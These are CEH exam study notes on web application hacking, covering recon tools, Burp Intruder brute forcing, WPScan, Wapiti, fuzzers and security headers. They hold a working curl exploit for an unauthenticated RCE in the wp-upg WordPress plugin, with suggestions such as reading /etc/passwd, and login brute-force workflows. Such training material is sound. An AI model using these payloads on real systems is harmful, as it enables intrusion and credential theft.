---
tags:
  - CEH-v13
  - web-application-hacking
  - owasp-zap
  - burp-suite
  - intruder
  - brute-force
  - wpscan
  - RCE
  - DAST
  - wapiti
  - wafw00f
  - whatweb
  - gobuster
  - dirb
  - wfuzz
  - web-footprinting
  - web-spidering
  - vulnerability-scanning
  - CWE
  - WSTG
aliases:
  - Web Application Hacking
  - Module 14
  - Burp Suite Intruder
date: 2026-06-24
---

# Hacking Web Applications — Module 14

## Overview

**Web applications** run in browsers using client-side scripts (HTML, JavaScript) and server-side scripts (ASP, PHP). They communicate via HTTP/HTTPS to databases and application servers.

**Attack surface** of a web application spans:
- Custom application code
- Third-party components and plugins
- Databases
- Web server software
- Operating system
- Network layer
- Security configuration

Web application attacks on **port 80/443** bypass firewalls and OS-level defenses — they go directly into application logic where corporate data lives.

---

## Web Application Attack Categories

| Attack Type | Description |
|---|---|
| **Injection** | SQL, command, LDAP, XML — malicious data interpreted as commands |
| **XSS (Cross-Site Scripting)** | Inject client-side scripts into pages viewed by other users |
| **CSRF** | Trick authenticated user into submitting unintended requests |
| **Broken Authentication** | Weak session management, credential exposure |
| **Broken Access Control** | Horizontal/vertical privilege escalation, IDOR |
| **Security Misconfiguration** | Default creds, verbose errors, open directories |
| **Insecure Deserialization** | Manipulate serialized objects to achieve RCE or privilege escalation |
| **Sensitive Data Exposure** | Credentials in cleartext, weak crypto |
| **Remote Code Execution (RCE)** | Execute arbitrary code on the server |
| **Directory Traversal** | Navigate outside webroot using `../` sequences |

---

## Phase 1: Web Infrastructure Footprinting

### Web Application Reconnaissance Goals

| Task | Purpose |
|---|---|
| **Server Discovery** | Identify physical servers — Whois, DNS interrogation, port scanning |
| **Service Discovery** | Enumerate open ports/services as potential attack paths |
| **Server Identification** | Banner grabbing — server type, version, OS |
| **Hidden Content Discovery** | Find unlisted pages, config files, backup archives |

---

### Nmap Aggressive Web Scan

```bash
nmap -T4 -A -v [target domain or IP]
```

| Flag | Meaning |
|---|---|
| `-T4` | Timing template 4 (aggressive — faster, noisier) |
| `-A` | Aggressive: OS detection + version detection + NSE scripts + traceroute |
| `-v` | Verbose — display all hosts and ports found |

**Output includes:** open ports, service versions, OS guess, NetBIOS name, DNS name, MAC address.

> [!tip] `-A` vs `-sV -sC`
> `-A` is a shorthand for `-sV -sC -O --traceroute` combined. For exam: `-A` = aggressive (OS + version + default scripts + traceroute). CEH commonly tests `-T4 -A -v` as the standard recon scan.

---

### Banner Grabbing (Web App Context)

```bash
telnet www.target.com 80
```

After connecting:
```
GET / HTTP/1.0
Host: www.target.com

```
*(Press Enter twice)*

**Example output reveals:**
- `Server: Microsoft-IIS/10.0` — IIS web server version
- `X-Powered-By: ASP.NET` — server-side technology stack

> [!important] Exam Tip
> Telnet banner grabbing reveals both the **web server software** (e.g., `Apache/2.4`, `Microsoft-IIS/10.0`) and the **server-side technology** (`ASP.NET`, `PHP`). CEH questions often ask you to identify one or both from a banner response.

---

### Web Spidering with OWASP ZAP

**OWASP ZAP (Zed Attack Proxy)** is an open-source integrated security testing platform for web applications. It combines:
- **Automated Scanner** (passive + active scanning)
- **Spider / Crawler** (map application structure)
- **Intercepting Proxy** (manual testing)
- **Active Scanner** (vulnerability testing)
- **Fuzzer, Intruder equivalents**

#### Spider vs Active Scan Distinction

| Mode | What It Does |
|---|---|
| **Spider (Crawl)** | Discovers all URLs/paths linked from the target — builds a site map |
| **Active Scan** | Sends attack payloads to discovered endpoints to find vulnerabilities |
| **Passive Scan** | Analyzes traffic without sending additional requests — lower noise |

#### ZAP Workflow

1. Launch ZAP: `zaproxy` (CLI) or Applications menu
2. **Automated Scan** → enter target URL → **Attack**
3. ZAP runs spider first → then active scan
4. Results appear in **Alerts tab** (vulnerabilities found)

#### Key ZAP Tabs

| Tab | Content |
|---|---|
| **Spider** | Discovered URLs during crawl |
| **Spider → URLs** | All discovered paths and files |
| **Spider → Messages** | Detailed HTTP request/response for each discovered URL |
| **Active Scan** | Real-time scan progress of active attack |
| **Alerts** | Vulnerabilities and issues found, sorted by risk level |

**Web spidering use cases for attackers:**
- Discover hidden pages not linked from main navigation
- Find backup files (`/backup.zip`, `/db.sql`)
- Uncover configuration/log files
- Map admin panels and API endpoints
- Identify new functionality not yet secured

> [!warning] OPSEC
> ZAP active scanning generates **high volumes of HTTP requests** and will trigger WAF/IDS alerts. Use passive/spider-only mode in stealth engagements.

---

### Web Application Vulnerability Scanning

#### SmartScanner

**SmartScanner** uses ML/AI to fingerprint targets and minimize false positives. Key vulnerability classes it detects:

| Vulnerability | CWE | Impact |
|---|---|---|
| **Password Sent Over HTTP** | CWE-319 | Credentials interceptable via sniffing |
| **X-Frame-Options Header Missing** | CWE-1021 | Site vulnerable to **clickjacking** |
| **X-Content-Type-Options Missing** | CWE-693 | Browser MIME sniffing → non-executable content treated as executable |
| **No HTTP→HTTPS Redirect** | CWE-319 | Cleartext transmission of sensitive info |

> [!important] Exam Tip — Security Headers
> These three missing headers are CEH-tested frequently:
> - **X-Frame-Options** → missing = **clickjacking** vulnerability
> - **X-Content-Type-Options: nosniff** → missing = **MIME sniffing** risk (browser executes wrong content type)
> - **Strict-Transport-Security (HSTS)** → missing = no enforced HTTPS

#### Other Web App Scanners (Know for CEH)

| Tool | Notes |
|---|---|
| **WPScan** | WordPress-specific scanner; enumerates plugins, themes, users, vulns |
| **Wapiti** | Black-box DAST; crawls then fuzzes for SQLi, XSS, RCE, path traversal |
| **Nikto** | Web server scanner; checks for misconfigs, default files, outdated software |
| **AppSpider** | Commercial DAST (Rapid7) |
| **Uniscan** | Checks for RFI, LFI, RCE, XSS, SQLi |

---

## Phase 2: Web Application Attacks

### Burp Suite Intruder — Brute Force Attack

**Burp Suite** is the de-facto web application security testing platform. Key components:

| Component | Function |
|---|---|
| **Proxy** | Intercept and modify browser↔server traffic |
| **Intruder** | Automated customizable attack tool (fuzzer, brute forcer) |
| **Repeater** | Manually replay and modify individual requests |
| **Scanner** (Pro) | Automated vulnerability scanner |
| **Sequencer** | Analyze randomness/entropy of session tokens |
| **Decoder** | Encode/decode data (Base64, URL, HTML, hex) |
| **Comparer** | Diff two requests/responses |

#### Burp Intruder Attack Types

| Attack Type | Description | Use Case |
|---|---|---|
| **Sniper** | Single payload set; one position at a time | Fuzzing one parameter |
| **Battering Ram** | Single payload set; same value inserted into ALL positions simultaneously | Username = password test |
| **Pitchfork** | Multiple payload sets; iterate all lists in parallel (1:1 pairing) | Known username → test password list |
| **Cluster Bomb** | Multiple payload sets; try ALL combinations (Cartesian product) | Unknown username AND password |

> [!important] Exam Tip
> **Cluster Bomb** = all permutations of multiple payload sets. This is the attack type used when both the username AND password are unknown. Up to 20 payload positions supported.

#### Burp Brute Force Workflow

**Step 1 — Configure browser proxy**
- Firefox: Settings → Network → Manual proxy → `127.0.0.1:8080`
- Enable "Also use for HTTPS"

**Step 2 — Intercept Login Request**
- Submit login with test credentials
- Burp Proxy intercepts the POST request

**Step 3 — Send to Intruder**
- Right-click the intercepted request → **Send to Intruder**

**Step 4 — Set Payload Positions**
- **Intruder → Positions tab**
- Click **Clear §** to remove default markers
- Select Attack type: **Cluster bomb**
- Highlight username value → **Add §**
- Highlight password value → **Add §**

Result: `username=§admin§&password=§password§`

**Step 5 — Load Wordlists**
- **Intruder → Payloads tab**
- Payload set 1 → Load → `username.txt`
- Payload set 2 → Load → `password.txt`

**Step 6 — Launch Attack**
- Click **Start attack**
- Monitor results for different **Status** and **Length** values

**Step 7 — Identify Valid Credentials**
- Successful login typically returns **HTTP 302** (redirect) with a **different response length**
- Invalid credentials return 200 with the same error page length

> [!tip] Identifying Success in Brute Force Results
> Sort by **Length** column — the outlier (different byte count) indicates the valid credential pair. Status 302 = server redirected = login successful.

---

### WordPress Reconnaissance with WPScan

**WPScan** is a WordPress security scanner — enumerates:
- WordPress version
- Installed **plugins** and their versions
- Installed **themes**
- User enumeration
- Known vulnerabilities (requires API token from wpscan.com)

```bash
wpscan --url http://target:8080/wordpress --api-token [API_TOKEN]
```

**Key output sections:**
- `[+] WordPress version` — identifies core version vulnerabilities
- `[+] Plugin(s) Identified` — lists plugins with associated CVEs
- `[i] Plugin vulnerabilities` — severity, CVE, PoC references

---

### Remote Code Execution (RCE) via WordPress Plugin

**RCE vulnerabilities** allow execution of arbitrary OS commands on the server without local access. Common attack vectors:
- Vulnerable plugins/themes (CMS ecosystem)
- Unvalidated file uploads
- Server-side template injection
- Deserialization
- Command injection in input fields

#### WP-UPG Plugin RCE (Unauthenticated)

The `wp-upg` (User Post Gallery) plugin contains an **unauthenticated RCE** vulnerability exploitable via the `admin-ajax.php` endpoint using the `exec` function in the `upg_datatable` action.

```bash
curl -i 'http://target:8080/wordpresssite/wp-admin/admin-ajax.php?action=upg_datatable&field=field:exec:whoami:NULL:NULL'
```

**Anatomy of the payload:**
- `action=upg_datatable` — triggers the vulnerable plugin action handler
- `field=field:exec:[COMMAND]:NULL:NULL` — passes OS command via `exec()` function
- `whoami` — replace with any OS command (e.g., `id`, `ls`, `cat /etc/passwd`)

**Expected output:** `nt authority\system` (or `root` on Linux) — confirms RCE as SYSTEM/root

> [!warning] Attack Impact
> Unauthenticated RCE as SYSTEM = full server compromise. Attacker can:
> - Read/modify any file on the server
> - Create backdoor accounts
> - Deploy webshells
> - Pivot to internal network

#### WPScan + RCE Attack Chain

```bash
# Step 1: Scan for vulnerable plugins
wpscan --url http://target/wp/ --api-token [TOKEN]

# Step 2: Identify vulnerable plugin (e.g., wp-upg)
# Scroll to "Plugin(s) Identified" → look for "Unauthenticated RCE"

# Step 3: Exploit
curl -i 'http://target/wp/wp-admin/admin-ajax.php?action=upg_datatable&field=field:exec:id:NULL:NULL'
```

---

## Phase 3: Dynamic Application Security Testing (DAST)

**DAST** = testing a running web application from the outside (black-box) by sending inputs and observing outputs. No source code access required.

### Wapiti — Black-Box Web App Scanner

**Wapiti** crawls the target website then fuzzes each discovered parameter for vulnerabilities.

**Detected vulnerability classes:**
- SQL Injection
- Blind SQL Injection
- XSS (Cross-Site Scripting)
- Command Injection
- Path Traversal / LFI
- Server-Side Request Forgery (SSRF)
- CRLF Injection (HTTP response splitting)
- Open Redirects
- Weak TLS/SSL configurations
- CSRF

#### Wapiti Workflow

```bash
# Install in virtual environment
cd wapiti
python3 -m venv wapiti3
. wapiti3/bin/activate
pip install .

# Run scan
wapiti -u https://www.target.com

# Report is auto-generated in HTML
cd /root/.wapiti/generated_report/
# File: target.com_YYYYMMDD_HHMM.html
```

**Report output:** HTML file with:
- Vulnerability list by type
- Affected URLs
- Payloads used
- Risk level (Critical/High/Medium/Low/Info)
- WSTG (Web Security Testing Guide) reference codes

#### WSTG Codes

**WSTG** = OWASP Web Security Testing Guide — standardized codes for vulnerability categories:

| WSTG Code Format | Example |
|---|---|
| `WSTG-X-Xxxxx-Xxxxxxx` | `WSTG-CLNT-09` (Clickjacking) |

> [!note] WSTG Reference
> Wapiti reports map each finding to an OWASP WSTG code. CEH may ask you to identify the WSTG code for specific vulnerability types (e.g., Clickjacking Protection = `WSTG-CLNT-09`).

---

## Phase 4: Additional Web Application Hacking Tools

These tools are referenced in CEH and tested conceptually. Know their purpose and primary usage:

### WAF Detection

**wafw00f** — identifies the presence and type of Web Application Firewalls:

```bash
wafw00f https://target.com
```

- Sends crafted HTTP requests and analyzes responses
- Fingerprints WAF vendor (Cloudflare, Akamai, AWS WAF, ModSecurity, etc.)
- Output: `The site https://target.com is behind [WAF Name]`

### Load Balancer Detection

```bash
lbd target.com
```

- **lbd (Load Balancing Detector)** — detects DNS-based and HTTP-based load balancing
- Useful for understanding infrastructure topology before targeting specific nodes

### WhatWeb — Technology Fingerprinting

```bash
whatweb -v www.target.com
whatweb -v www.target.com -a 3  # aggression level 1-4
```

- Identifies: web server, CMS, JavaScript frameworks, analytics, hosting provider
- Output can be saved to log file with `-l` flag
- More comprehensive than banner grabbing — detects back-end technologies

### Dirb — Web Content Scanner

```bash
dirb http://target.com /usr/share/dirb/wordlists/common.txt
```

- Brute-forces directories and files using a wordlist
- Reports HTTP status codes for each tested path
- Default wordlist: `/usr/share/dirb/wordlists/common.txt`

### Gobuster — Fast Directory/DNS Brute Force

```bash
# Directory mode
gobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt

# DNS mode
gobuster dns -d target.com -w /usr/share/wordlists/subdomains.txt

# VHost mode
gobuster vhost -u http://target.com -w vhosts.txt
```

**Gobuster vs Dirb:**

| Feature | Gobuster | Dirb |
|---|---|---|
| Language | Go | C |
| Speed | Faster (concurrent) | Slower |
| DNS enumeration | Yes | No |
| VHost fuzzing | Yes | No |

### Wfuzz — Web Application Fuzzer

```bash
# Basic directory fuzzing
wfuzz -c -w /usr/share/wordlists/dirb/common.txt --hc 404 http://target.com/FUZZ

# Parameter fuzzing
wfuzz -c -w passwords.txt -d "username=admin&password=FUZZ" http://target.com/login.php

# Filter by status code
wfuzz -c -w wordlist.txt --hc 404,403 http://target.com/FUZZ
```

| Flag | Meaning |
|---|---|
| `-c` | Colorized output |
| `-w` | Wordlist file |
| `--hc` | Hide responses with specified HTTP codes |
| `--sc` | Show only responses with specified HTTP codes |
| `FUZZ` | Placeholder — wordlist items are substituted here |
| `-d` | POST data body |

**Wfuzz use cases:**
- Directory/file enumeration
- Parameter fuzzing (SQLi, XSS payload discovery)
- Brute force login forms
- Header fuzzing

### Sn1per — Automated Recon & Vulnerability Scanner

```bash
sniper -t www.target.com
sniper -t www.target.com -m web
```

- Automated recon + vulnerability scanning framework
- Integrates Nmap, WhatWeb, Nikto, Dirb, Wfuzz, and others in a single pipeline
- Saves results to text file with `-o` or via `-m` (mode) flag

---

## Defense and Detection

### Secure HTTP Response Headers (CEH-Tested)

| Header | Value | Protects Against |
|---|---|---|
| `X-Frame-Options` | `DENY` or `SAMEORIGIN` | Clickjacking |
| `X-Content-Type-Options` | `nosniff` | MIME type sniffing |
| `Content-Security-Policy` | `default-src 'self'` | XSS, data injection |
| `Strict-Transport-Security` | `max-age=31536000` | SSL stripping, downgrade attacks |
| `Referrer-Policy` | `no-referrer` | Referer header leakage |
| `Permissions-Policy` | `geolocation=()` | Feature abuse |

### WordPress Hardening

- Keep WordPress core, plugins, and themes updated
- Remove unused/deactivated plugins (attack surface reduction)
- Use API token authentication for WPScan scanning (rate-limited without)
- Restrict `wp-admin` access by IP
- Disable `admin-ajax.php` for unauthenticated users where possible
- Monitor plugin activity for unauthenticated AJAX handlers

---

## Exam Cheatsheet

### Reconnaissance Commands

| Tool | Command | Purpose |
|---|---|---|
| `nmap` | `nmap -T4 -A -v [target]` | Full aggressive scan — OS, services, scripts |
| `telnet` | `telnet target 80` → `GET / HTTP/1.0` | Banner grab — server type/version |
| `zaproxy` | GUI: Automated Scan → URL → Attack | Spider + active scan + alerts |
| `whatweb` | `whatweb -v target.com` | Tech stack fingerprinting |
| `wafw00f` | `wafw00f https://target.com` | WAF detection + vendor ID |

### Burp Suite Intruder

| Attack Type | Payload Sets | Use When |
|---|---|---|
| **Sniper** | 1 | Single unknown parameter |
| **Battering Ram** | 1 (all positions same) | Same value in multiple positions |
| **Pitchfork** | Multiple (parallel) | Known username + unknown password |
| **Cluster Bomb** | Multiple (all combinations) | Unknown username AND password |

**Success indicator in Intruder results:** HTTP **302** redirect + different **response Length**

### Web Scanning Tools

| Tool | Type | Key Command |
|---|---|---|
| `wapiti` | Black-box DAST | `wapiti -u https://target.com` |
| `wpscan` | WordPress scanner | `wpscan --url http://target --api-token [TOKEN]` |
| `gobuster` | Dir/DNS brute force | `gobuster dir -u http://target -w wordlist.txt` |
| `dirb` | Dir brute force | `dirb http://target.com` |
| `wfuzz` | Web fuzzer | `wfuzz -c -w list.txt --hc 404 http://target/FUZZ` |
| `sniper` | Auto recon + scan | `sniper -t target.com -m web` |

### RCE via wp-upg Plugin

```bash
curl -i 'http://target/wp/wp-admin/admin-ajax.php?action=upg_datatable&field=field:exec:[COMMAND]:NULL:NULL'
```

Replace `[COMMAND]` with: `whoami`, `id`, `ls`, `cat /etc/passwd`, etc.

### Security Headers (Missing = Vulnerable)

| Missing Header | Vulnerability |
|---|---|
| `X-Frame-Options` | **Clickjacking** |
| `X-Content-Type-Options` | **MIME sniffing** → non-exec content executed |
| `HTTPS redirect` | **CWE-319** — cleartext transmission |
| `HSTS` | **SSL stripping / downgrade attack** |

### Key CWEs for CEH

| CWE | Name | Attack |
|---|---|---|
| **CWE-319** | Cleartext Transmission of Sensitive Info | Password sniffing on HTTP |
| **CWE-1021** | Improper Restriction of Rendered UI (X-Frame-Options missing) | Clickjacking |
| **CWE-693** | Protection Mechanism Failure (X-Content-Type-Options missing) | MIME sniffing |

### OWASP ZAP Tabs Reference

| Tab | Use |
|---|---|
| Spider → URLs | All discovered paths |
| Spider → **Messages** | Detailed HTTP info per URL |
| Active Scan | Attack progress |
| Alerts | Vulnerabilities found |

### Key Distinctions

| Concept | Detail |
|---|---|
| Spider vs Active Scan | Spider = discovery (passive map); Active Scan = attack payloads |
| DAST | Tests running app from outside — no source code needed |
| Cluster Bomb | All permutations of multiple payload lists (username × password) |
| Pitchfork | Parallel iteration — pairs payload 1 with payload 1, 2 with 2, etc. |
| WPScan API token | Required for CVE data; free registration at wpscan.com |
| Wapiti report | HTML file in `/root/.wapiti/generated_report/` |
| wafw00f | Identifies WAF vendor from fingerprinted HTTP responses |
| Gobuster vs Dirb | Gobuster = faster Go tool with DNS/VHost modes; Dirb = older C tool |
